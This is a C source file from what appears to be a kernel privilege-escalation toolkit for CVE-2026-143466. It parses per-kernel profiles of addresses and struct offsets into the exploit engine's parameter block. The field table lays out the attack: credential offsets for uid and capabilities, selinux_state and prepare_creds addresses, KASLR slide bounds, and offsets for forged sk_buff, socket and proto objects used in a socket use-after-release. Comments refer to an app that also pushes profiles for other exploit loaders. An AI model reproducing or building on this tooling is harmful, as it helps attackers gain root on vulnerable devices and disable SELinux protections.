/*
 * CVE-2026-143466 profile -> uar466_kp loader.
 *
 * One HOCON-ish profile per kernel build, the same file format the app already
 * pushes for the timer and DirtyWrap loaders: `key = value` lines, `#` and
 * `//` comments, optional quotes.  The keys are the template's KP_ names with
 * the prefix dropped and lowercased.
 *
 * The loader is strict in one direction and lazy in the other:
 *   - an unknown key is an error, because a typo in a kernel address would
 *     otherwise silently leave the field zero and the engine would refuse a
 *     profile that looks complete in the file;
 *   - a missing key just stays zero, and kernel_params_complete() then refuses
 *     to run.  A partial profile can never reach a socket.
 */
#define _GNU_SOURCE
#include <ctype.h>
#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "uar466_params.h"

struct uar466_kp uar466_kp;

#define MAX_CONF_BYTES (16384)
#define MAX_FIELDS 96

enum kp_kind { KP_U32, KP_U64, KP_STR };

struct kp_field {
    const char *key;
    enum kp_kind kind;
    unsigned int off; /* offsetof into struct uar466_kp */
    unsigned int len; /* KP_STR only */
};

/* The key text is the struct member unless the second argument is a string
 * literal, which is how the two keys that every profile carries under the
 * app's own names are aliased ("release" -> kernel_release). */
#define F32(name, member)                                                     \
    { (name)[0] ? (name) : #member, KP_U32,                                   \
      offsetof(struct uar466_kp, member), 0 }
#define F64(name, member)                                                     \
    { (name)[0] ? (name) : #member, KP_U64,                                   \
      offsetof(struct uar466_kp, member), 0 }
#define FS(name, member)                                                      \
    { (name)[0] ? (name) : #member, KP_STR,                                   \
      offsetof(struct uar466_kp, member), sizeof(uar466_kp.member) }

/*
 * Every field the engine reads.  The key text is the struct member, which is
 * the KP_ name lowercased: KP_OFF_SKB_SK <-> off_skb_sk.  Empty names mean
 * "the member's own name".
 */
static const struct kp_field kp_fields[] = {
    FS("exploit", exploit),
    FS("release", kernel_release),
    FS("ksu_kmi", ksu_kmi),
    F64("page_size", page_size),
    F64("schema_version", schema_version),
    FS("", kernel_build),

    F64("", sock_rfree_jt),
    F64("", sock_wfree_jt),
    F64("", selinux_state),
    F64("", init_task),
    F64("", prepare_creds),
    F64("", tcp_memory_per_cpu_fw_alloc),
    F64("", ctl_entry),
    F64("", ctl_data),

    F64("", anchor_m_next_cjt),
    F64("", anchor_cs_start_cjt),
    F64("", anchor_bit_wait_e80),
    F64("", anchor_show_map_cjt),
    F64("", anchor_show_smap_cjt),
    F64("", anchor_selinux_sk_free_cjt),
    F64("", anchor_mount_lock),
    F64("", anchor_rename_lock4),

    F64("", kaslr_align),
    F64("", kaslr_max_slide),
    F64("", direct_map_base),
    F64("", page_offset),
    F64("", base_mask),
    F64("", skb_bad_head),

    F32("", event_inet_sock_set_state),
    F32("", event_kmem_cache_alloc),
    F32("", event_mm_page_alloc),
    F64("", memstart_align),
    F32("", uds_order),
    F32("", uds_gfp),
    F64("", uds_header_len),
    F64("", tcpv6_req_bytes),
    F64("", cred_req_bytes),
    F64("", prepare_creds_callsite_off),

    F32("", off_task_tasks),
    F32("", off_task_tasks_prev),
    F32("", off_task_cred),
    F32("", off_cred_uid),
    F32("", off_cred_gid),
    F32("", off_cred_euid),
    F32("", off_cred_egid),
    F32("", off_cred_fsuid),
    F32("", off_cred_fsgid),
    F32("", off_cred_cap_prm),
    F32("", off_cred_cap_eff),
    F32("", off_cred_cap_bset),
    F32("", off_cred_cap_inh),
    F32("", off_cred_securebits),
    F32("", off_ctl_data),
    F32("", off_ctl_data_hi),

    F32("", off_sock_rmem_alloc),
    F32("", off_sock_sk_prot),
    F32("", off_sock_sk_forward_alloc),
    F32("", off_sock_sk_wmem_alloc),
    F32("", off_proto_memory_allocated),
    F32("", off_proto_per_cpu_fw_alloc),
    F32("", off_skb_sk),
    F32("", off_skb_destructor),
    F32("", off_skb_truesize),
    F32("", off_skb_users),
    F32("", off_skb_head),
    F32("", off_skb_end),
    F32("", off_skb_cloned),
    F32("", off_skb_active_extensions),
    F32("", off_skb_fclone_ref),
    F32("", off_skb_shinfo_dataref),

    F32("", off_ipv6_pinfo_acl),
    F32("", off_ipv6_pinfo_opt),
    F32("", off_ipv6_pinfo_pktoptions),
    F32("", off_ipv6_pinfo_rxpmtu),

    F64("", tcpv6_object_bytes),
    F32("", tcpv6_objects_per_slab),
    F32("", off_tcp6_pinfo),
    F64("", off_fake_skb),
    F64("", off_fake_shinfo),
    F64("", off_fake_sock),
    F64("", off_fake_proto),
    F64("", off_fake_dummy),

    F32("", churn_rounds),
    F32("", churn_sockets),
    F32("", release_delay_ms),
};

static const struct kp_field *find_field(const char *key) {
    for (size_t i = 0; i < sizeof(kp_fields) / sizeof(kp_fields[0]); i++)
        if (!strcmp(kp_fields[i].key, key)) return &kp_fields[i];
    return NULL;
}

static int parse_u64(const char *s, unsigned long *out) {
    char *end = NULL;
    unsigned long v;

    if (!*s) return -1;
    errno = 0;
    v = strtoul(s, &end, 0);
    if (errno != 0 || end == s) return -1;
    while (*end == ' ' || *end == '\t') end++;
    if (*end) return -1;
    *out = v;
    return 0;
}

static int set_field(const struct kp_field *f, const char *value,
                     char *why, unsigned long why_len) {
    unsigned char *base = (unsigned char *)&uar466_kp;

    if (f->kind == KP_STR) {
        if (strlen(value) >= f->len) {
            snprintf(why, why_len, "%s is longer than %u bytes", f->key,
                     f->len - 1);
            return -1;
        }
        snprintf((char *)(base + f->off), f->len, "%s", value);
        return 0;
    }
    unsigned long v;
    if (parse_u64(value, &v)) {
        snprintf(why, why_len, "%s: '%s' is not a number", f->key, value);
        return -1;
    }
    if (f->kind == KP_U32) {
        if (v > 0xffffffffUL) {
            snprintf(why, why_len, "%s: %lu does not fit in 32 bits", f->key, v);
            return -1;
        }
        *(unsigned int *)(base + f->off) = (unsigned int)v;
    } else {
        *(unsigned long *)(base + f->off) = v;
    }
    return 0;
}

/* Strip comments, trim, drop escapes of the two supported quote styles. */
static int parse_line(char *line, char *key, size_t key_len, char *value,
                      size_t value_len) {
    char *hash = strchr(line, '#');
    char *dsl = strstr(line, "//");
    char *eq;
    size_t n;

    if (hash) *hash = '\0';
    if (dsl) *dsl = '\0';
    eq = strchr(line, '=');
    if (!eq) return 0; /* blank or comment-only line */
    *eq = '\0';
    char *k = line;
    char *v = eq + 1;
    while (*k == ' ' || *k == '\t') k++;
    n = strlen(k);
    while (n && (k[n - 1] == ' ' || k[n - 1] == '\t')) k[--n] = '\0';
    while (*v == ' ' || *v == '\t') v++;
    n = strlen(v);
    while (n && (v[n - 1] == ' ' || v[n - 1] == '\t')) v[--n] = '\0';
    if (n >= 2 && ((v[0] == '"' && v[n - 1] == '"') ||
                   (v[0] == '\'' && v[n - 1] == '\''))) {
        v++;
        n -= 2;
        v[n] = '\0';
    }
    if (!*k || !*v || strlen(k) >= key_len || strlen(v) >= value_len)
        return 0;
    snprintf(key, key_len, "%s", k);
    snprintf(value, value_len, "%s", v);
    return 1;
}

void uar466_params_reset(void) { memset(&uar466_kp, 0, sizeof(uar466_kp)); }

int uar466_params_load(const char *path, char *why, unsigned long why_len) {
    char *buf;
    FILE *f = fopen(path, "r");
    long size;
    int line_no = 0;
    int seen = 0;

    memset(&uar466_kp, 0, sizeof(uar466_kp));
    if (!f) {
        snprintf(why, why_len, "cannot open %s", path ? path : "(null)");
        return -1;
    }
    if (fseek(f, 0, SEEK_END) != 0 || (size = ftell(f)) < 0 ||
        size > MAX_CONF_BYTES) {
        fclose(f);
        snprintf(why, why_len, "%s is not a regular profile or is too big",
                 path);
        return -1;
    }
    rewind(f);
    buf = malloc((size_t)size + 1);
    if (!buf) {
        fclose(f);
        snprintf(why, why_len, "out of memory reading %s", path);
        return -1;
    }
    if (fread(buf, 1, (size_t)size, f) != (size_t)size) {
        free(buf);
        fclose(f);
        snprintf(why, why_len, "short read on %s", path);
        return -1;
    }
    fclose(f);
    buf[size] = '\0';

    for (char *line = buf; line && *line;) {
        char *nl = strchr(line, '\n');
        char key[64], value[256];
        const struct kp_field *field;

        line_no++;
        if (nl) *nl = '\0';
        if (!parse_line(line, key, sizeof(key), value, sizeof(value))) {
            line = nl ? nl + 1 : NULL;
            continue;
        }
        field = find_field(key);
        if (!field) {
            snprintf(why, why_len, "line %d: unknown key '%s'", line_no, key);
            free(buf);
            memset(&uar466_kp, 0, sizeof(uar466_kp));
            return -1;
        }
        if (set_field(field, value, why, why_len)) {
            free(buf);
            memset(&uar466_kp, 0, sizeof(uar466_kp));
            return -1;
        }
        seen++;
        line = nl ? nl + 1 : NULL;
    }
    free(buf);
    if (!seen) {
        snprintf(why, why_len, "%s has no fields", path);
        return -1;
    }
    if (!uar466_kp.kernel_release[0]) {
        snprintf(why, why_len, "%s has no release", path);
        memset(&uar466_kp, 0, sizeof(uar466_kp));
        return -1;
    }
    return 0;
}

const char *uar466_params_release(void) { return uar466_kp.kernel_release; }
